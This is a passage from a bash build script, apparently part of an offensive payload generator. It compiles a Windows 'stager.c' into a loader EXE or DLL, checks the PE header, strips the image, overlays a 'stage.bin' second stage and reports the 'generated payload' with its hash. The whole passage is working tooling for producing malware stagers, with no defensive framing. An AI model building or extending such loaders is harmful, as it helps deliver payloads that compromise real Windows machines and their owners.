	BUILT="loader_out.dll"
else
	"${CC_CMD[@]}" $RELEASE_CFLAGS -Wall -Wextra ${DEBUG_FLAG:+-DDEBUG} $EMBED_FLAG -DUNICODE -D_UNICODE \
		-DWINVER=0x0601 -D_WIN32_WINNT=0x0601 -c stager.c -o host.o
	link_pe loader_out.exe CONSOLE main 0 host.o $HOST_OBJS
	BUILT="loader_out.exe"
fi

# ---- sanity check the PE before copying it out ----
if [[ ! -s "$BUILT" ]]; then
	echo "[-] link produced an empty output" >&2
	exit 1
fi
magic="$(head -c 2 "$BUILT" | od -An -tx1 | tr -d ' \n')"
if [[ "$magic" != "4d5a" ]]; then
	echo "[-] output is not a PE ($magic)" >&2
	exit 1
fi
strip_image "$BUILT"
if [[ "$EMBED_PAYLOAD" == 0 ]]; then
	overlay_image "$BUILT" stage.bin
fi

cp "$BUILT" "$OUTPUT_ABS"
SIZE="$(wc -c <"$OUTPUT_ABS" | tr -d '[:space:]')"
echo "[+] generated payload: $OUTPUT_ABS ($SIZE bytes)"
if command -v sha256sum >/dev/null 2>&1; then
	echo "    sha256: $(sha256sum "$OUTPUT_ABS" | awk '{print $1}')"
elif command -v shasum >/dev/null 2>&1; then
	echo "    sha256: $(shasum -a 256 "$OUTPUT_ABS" | awk '{print $1}')"
fi
